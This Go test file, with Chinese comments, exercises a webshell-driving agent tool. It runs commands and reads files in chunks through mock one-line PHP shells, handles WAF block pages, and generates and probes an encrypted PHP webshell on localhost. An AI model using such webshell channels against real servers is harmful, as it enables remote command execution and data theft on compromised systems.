package server

// WebShell agent 工具面的验收测试：哨兵命中/未命中两条路径 + 分块读。
// 用一个「真执行」的 mock 一句话马（php 型：POST c=<cmd>，回显 stdout），
// 以及一个「吞掉一切」的 WAF mock，覆盖灰产目标上最常见的两种响应形态。

import (
	"context"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/chu0119/pojun/agent"
	"github.com/chu0119/pojun/config"
	"github.com/chu0119/pojun/db"
	"github.com/chu0119/pojun/shellgen"
	"github.com/chu0119/pojun/vault"
)

func wsTestServer(t *testing.T) (*Server, int64) {
	t.Helper()
	dsn, derr := config.TestDatabaseDSN()
	if derr != nil {
		t.Skip("POJUN_PG_DSN 未设置")
	}
	pg, err := db.Open(dsn)
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	vs, err := vault.Open(dir, dir, pg)
	if err != nil {
		t.Fatal(err)
	}
	s := &Server{m: &Manager{pg: pg}, vault: vs}
	var expID, taskID int64
	if err := pg.QueryRow(`INSERT INTO explorations(goal,status) VALUES('ws agent test','open') RETURNING id`).Scan(&expID); err != nil {
		t.Fatal(err)
	}
	if err := pg.QueryRow(`INSERT INTO tasks(name,goal,description,status,exploration_id) VALUES('ws agent','x','x','running',$1) RETURNING id`, expID).Scan(&taskID); err != nil {
		t.Fatal(err)
	}
	return s, taskID
}

// TestWebshellAgentSentinel 覆盖哨兵命中：命令真执行，stdout 只含标记之间内容，
// 页面噪声（前后 HTML）被剥掉。
func TestWebshellAgentSentinel(t *testing.T) {
	if _, err := exec.LookPath("bash"); err != nil {
		t.Skip("需要 bash")
	}
	s, taskID := wsTestServer(t)
	// mock 一句话马：body 是 c=<cmd>，把 <cmd> 交给 bash 执行后回显。
	// 故意在前后各加一段 HTML 噪声，模拟真实马带模板头尾。
	target := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		// 模拟 PHP 的 form 解析：先按 & 切参数，再对值做 url decode。
		// 这是唯一能暴露「命令里含 & 就被截断」的写法。
		cmd := wsFormValue(string(b), "c")
		out, _ := exec.Command("bash", "-c", cmd).CombinedOutput()
		_, _ = w.Write([]byte("<html><body>header-noise\n" + string(out) + "\nfooter-noise</body></html>"))
	}))
	defer target.Close()

	id, err := s.WebshellAgentCreate(context.Background(), agent.WebshellAgentSave{
		TaskID: taskID, URL: target.URL, Method: "POST", BodyTemplate: "c={cmd}",
		Encoding: "raw", Kind: "php", OS: "linux", Authorized: true, Actor: "agent",
	})
	if err != nil {
		t.Fatalf("登记失败: %v", err)
	}
	res, err := s.WebshellAgentExec(context.Background(), id, "id -u", "agent")
	if err != nil {
		t.Fatalf("执行失败: %v", err)
	}
	if !res.Wrapped {
		t.Fatalf("哨兵应命中，实际未命中 raw_head=%q", res.RawHead)
	}
	if strings.Contains(res.Stdout, "header-noise") || strings.Contains(res.Stdout, "footer-noise") {
		t.Fatalf("页面噪声未被剥离: %q", res.Stdout)
	}
	if strings.TrimSpace(res.Stdout) == "" {
		t.Fatalf("stdout 为空，命令可能未执行")
	}

	// 以 # 开头的命令：哨兵必须换行分隔，否则 # 会把结尾哨兵一起注释掉，
	// 结果被误判成「马失效」。空输出才是正确结果。
	res2, err := s.WebshellAgentExec(context.Background(), id, "# comment only", "agent")
	if err != nil {
		t.Fatalf("执行失败: %v", err)
	}
	if !res2.Wrapped {
		t.Fatalf("注释开头的命令哨兵未命中（被 # 吃掉了）: raw_head=%q", res2.RawHead)
	}
	if strings.TrimSpace(res2.Stdout) != "" {
		t.Fatalf("纯注释命令应无输出，实际 %q", res2.Stdout)
	}
}

// TestWebshellAgentSentinelMiss 覆盖「吞掉型」响应：HTTP 200 + 拦截页，
// 必须判为哨兵未命中并给 raw_head，绝不能把 HTML 当命令输出。
func TestWebshellAgentSentinelMiss(t *testing.T) {
	s, taskID := wsTestServer(t)
	target := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(200)
		_, _ = w.Write([]byte(`<html><head><title>Just a moment...</title></head><body>Checking your browser</body></html>`))
	}))
	defer target.Close()

	id, err := s.WebshellAgentCreate(context.Background(), agent.WebshellAgentSave{
		TaskID: taskID, URL: target.URL, Method: "POST", BodyTemplate: "c={cmd}",
		Encoding: "raw", Kind: "php", OS: "linux", Authorized: true, Actor: "agent",
	})
	if err != nil {
		t.Fatalf("登记失败: %v", err)
	}
	res, err := s.WebshellAgentExec(context.Background(), id, "id", "agent")
	if err != nil {
		t.Fatalf("执行不应返回 err（哨兵未命中是业务结果）: %v", err)
	}
	if res.Wrapped {
		t.Fatalf("哨兵不应命中")
	}
	if res.Stdout != "" {
		t.Fatalf("未命中时 stdout 必须为空，实际 %q", res.Stdout)
	}
	if !strings.Contains(res.RawHead, "Just a moment") {
		t.Fatalf("raw_head 应包含原始响应片段，实际 %q", res.RawHead)
	}
	if res.Note == "" {
		t.Fatalf("未命中时必须给出语义化说明")
	}
}

// TestWebshellAgentReadFile 分块读：写一个已知内容的文件，读第一段与第二段，
// 校验 base64 解码后的字节与源文件一致，并验证 EOF 判定。
func TestWebshellAgentReadFile(t *testing.T) {
	if _, err := exec.LookPath("bash"); err != nil {
		t.Skip("需要 bash")
	}
	// WSL 的 bash 读不了 C:\... 临时文件路径（本机 LookPath 命中的就是 WSL），
	// 该测试会把路径交给 bash 执行，必须跳过。
	requireBashForServerWindowsPaths(t)
	s, taskID := wsTestServer(t)
	target := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		cmd := wsFormValue(string(b), "c")
		out, _ := exec.Command("bash", "-c", cmd).CombinedOutput()
		_, _ = w.Write([]byte(string(out)))
	}))
	defer target.Close()

	dir := t.TempDir()
	src := dir + "/src.bin"
	content := []byte("ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789")
	if err := os.WriteFile(src, content, 0o644); err != nil {
		t.Fatal(err)
	}
	id, err := s.WebshellAgentCreate(context.Background(), agent.WebshellAgentSave{
		TaskID: taskID, URL: target.URL, Method: "POST", BodyTemplate: "c={cmd}",
		Encoding: "raw", Kind: "php", OS: "linux", Authorized: true, Actor: "agent",
	})
	if err != nil {
		t.Fatalf("登记失败: %v", err)
	}
	// 第一段 10 字节
	c1, err := s.WebshellAgentReadFile(context.Background(), id, src, 0, 10, "agent")
	if err != nil {
		t.Fatalf("读第一段失败: %v", err)
	}
	got1, _ := base64.StdEncoding.DecodeString(c1.Data)
	if string(got1) != "ABCDEFGHIJ" {
		t.Fatalf("第一段内容错误: %q", string(got1))
	}
	if c1.EOF {
		t.Fatalf("第一段不应 EOF")
	}
	// 第二段从 offset=10 读 10 字节
	c2, err := s.WebshellAgentReadFile(context.Background(), id, src, 10, 10, "agent")
	if err != nil {
		t.Fatalf("读第二段失败: %v", err)
	}
	got2, _ := base64.StdEncoding.DecodeString(c2.Data)
	if string(got2) != "KLMNOPQRST" {
		t.Fatalf("第二段内容错误: %q", string(got2))
	}
	// 第三段从 offset=20 读 100 字节（超出剩余），应 EOF
	c3, err := s.WebshellAgentReadFile(context.Background(), id, src, 20, 100, "agent")
	if err != nil {
		t.Fatalf("读第三段失败: %v", err)
	}
	got3, _ := base64.StdEncoding.DecodeString(c3.Data)
	if string(got3) != "UVWXYZ0123456789" {
		t.Fatalf("第三段内容错误: %q", string(got3))
	}
	if !c3.EOF {
		t.Fatalf("读到文件尾应 EOF")
	}
	_ = strconv.Itoa(0)
}

// wsFormValue 按 PHP 的 $_POST 口径解析 form body：先按 & 切参数，
// 再对值做 url decode（+ 还原成空格）。用它做 mock 才能复现真实客户端行为。
func wsFormValue(body, key string) string {
	for _, kv := range strings.Split(body, "&") {
		k, v, ok := strings.Cut(kv, "=")
		if !ok || k != key {
			continue
		}
		if s, err := url.QueryUnescape(v); err == nil {
			return s
		}
		return v
	}
	return ""
}

// TestWebshellAgentFormEncoding 是 form 编码的回归测试。
// 两个曾经的真 bug：
//  1. {cmd} 不编码 → 命令里的 & 把 body 切成两个参数，后半截丢失
//  2. {b64} 不编码 → base64 里的 + 被 form 解析成空格，解码直接失败
//
// 两者都只在「命令有特殊字符」时暴露，简单 id 命令永远测不出来。
func TestWebshellAgentFormEncoding(t *testing.T) {
	if _, err := exec.LookPath("bash"); err != nil {
		t.Skip("需要 bash")
	}
	s, taskID := wsTestServer(t)

	var (
		mu     sync.Mutex
		gotCmd []string
	)
	target := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		cmd := wsFormValue(string(b), "c")
		mu.Lock()
		gotCmd = append(gotCmd, cmd)
		mu.Unlock()
		out, _ := exec.Command("bash", "-c", cmd).CombinedOutput()
		_, _ = w.Write([]byte(string(out)))
	}))
	defer target.Close()

	// 场景一：命令含 & 和空格，必须完整到达目标
	id, err := s.WebshellAgentCreate(context.Background(), agent.WebshellAgentSave{
		TaskID: taskID, URL: target.URL, Method: "POST", BodyTemplate: "c={cmd}",
		Encoding: "raw", Kind: "php", OS: "linux", Authorized: true, Actor: "agent",
	})
	if err != nil {
		t.Fatalf("登记失败: %v", err)
	}
	res, err := s.WebshellAgentExec(context.Background(), id, `printf '%s' "a b" && echo TAIL`, "agent")
	if err != nil {
		t.Fatalf("执行失败: %v", err)
	}
	if !strings.Contains(res.Stdout, "TAIL") {
		mu.Lock()
		snapshot := append([]string(nil), gotCmd...)
		mu.Unlock()
		t.Fatalf("& 之后的命令段丢失了，说明 body 被截断。stdout=%q 到达目标=%q",
			res.Stdout, snapshot)
	}
	if !strings.Contains(res.Stdout, "a b") {
		t.Fatalf("空格或引号没送达: %q", res.Stdout)
	}

	// 场景二：base64 模板，命令的 base64 里含 +（~ 的 base64 是 fn5+）
	b64Srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		enc := wsFormValue(string(b), "c")
		if !strings.Contains(enc, "+") && !strings.Contains(enc, "/") {
			t.Logf("注意：本次 base64 不含 + / ，未能覆盖转义路径：%s", enc)
		}
		raw, derr := base64.StdEncoding.DecodeString(enc)
		if derr != nil {
			// 这正是 + 被当空格时的症状
			w.WriteHeader(500)
			_, _ = w.Write([]byte("b64 decode failed: " + derr.Error()))
			return
		}
		out, _ := exec.Command("bash", "-c", string(raw)).CombinedOutput()
		_, _ = w.Write([]byte(string(out)))
	}))
	defer b64Srv.Close()

	id3, err := s.WebshellAgentCreate(context.Background(), agent.WebshellAgentSave{
		TaskID: taskID, URL: b64Srv.URL, Method: "POST", BodyTemplate: "c={b64}",
		Encoding: "base64", Kind: "php", OS: "linux", Authorized: true, Actor: "agent",
	})
	if err != nil {
		t.Fatalf("登记失败: %v", err)
	}
	res3, err := s.WebshellAgentExec(context.Background(), id3, "echo ~~~", "agent")
	if err != nil {
		t.Fatalf("执行失败: %v", err)
	}
	if !res3.Wrapped || !strings.Contains(res3.Stdout, "~~~") {
		t.Fatalf("base64 通道失败（+ 号很可能被 form 吃成空格）: wrapped=%v stdout=%q note=%q raw=%q",
			res3.Wrapped, res3.Stdout, res3.Note, res3.RawHead)
	}
}

// TestWebshellAgentEncChannel 加密马的完整链路：真 PHP 跑生成的 phpenc，
// 登记 → webshell_probe → webshell_exec 全走驱动。
// 之前探活走的是明文模板通道，加密马没有 {cmd} 可替换，必然报「未找到标记」，
// 这个测试就是那条回归线。
func TestWebshellAgentEncChannel(t *testing.T) {
	phpPath, err := exec.LookPath("php")
	if err != nil {
		t.Skip("需要 php")
	}
	s, taskID := wsTestServer(t)

	g, err := shellgen.GenerateEnc("php", true)
	if err != nil {
		t.Fatalf("生成加密马失败: %v", err)
	}
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "e.php"), []byte(g.Content), 0o644); err != nil {
		t.Fatal(err)
	}
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	port := l.Addr().(*net.TCPAddr).Port
	l.Close()
	php := exec.Command(phpPath, "-S", fmt.Sprintf("127.0.0.1:%d", port), "-t", dir)
	if err := php.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = php.Process.Kill() }()
	time.Sleep(700 * time.Millisecond)

	targetURL := fmt.Sprintf("http://127.0.0.1:%d/e.php", port)
	id, err := s.WebshellAgentCreate(context.Background(), agent.WebshellAgentSave{
		TaskID: taskID, URL: targetURL, Kind: "phpenc", Secret: g.KeyB64,
		Encoding: "raw", OS: "linux", Actor: "agent",
	})
	if err != nil {
		t.Fatalf("登记加密马失败: %v", err)
	}

	pr, err := s.WebshellAgentProbe(context.Background(), id, "agent")
	if err != nil {
		t.Fatalf("探活不应返回 err: %v", err)
	}
	if !pr.Alive {
		t.Fatalf("加密马应探活成功: status=%d detail=%q", pr.Status, pr.Detail)
	}
	t.Logf("加密马探活: %s", pr.Detail)

	res, err := s.WebshellAgentExec(context.Background(), id, "id -u", "agent")
	if err != nil {
		t.Fatalf("加密通道执行失败: %v", err)
	}
	if !res.Wrapped || strings.TrimSpace(res.Stdout) == "" {
		t.Fatalf("加密通道无输出: wrapped=%v stdout=%q note=%q", res.Wrapped, res.Stdout, res.Note)
	}
	t.Logf("加密通道 id -u → %q", strings.TrimSpace(res.Stdout))
}
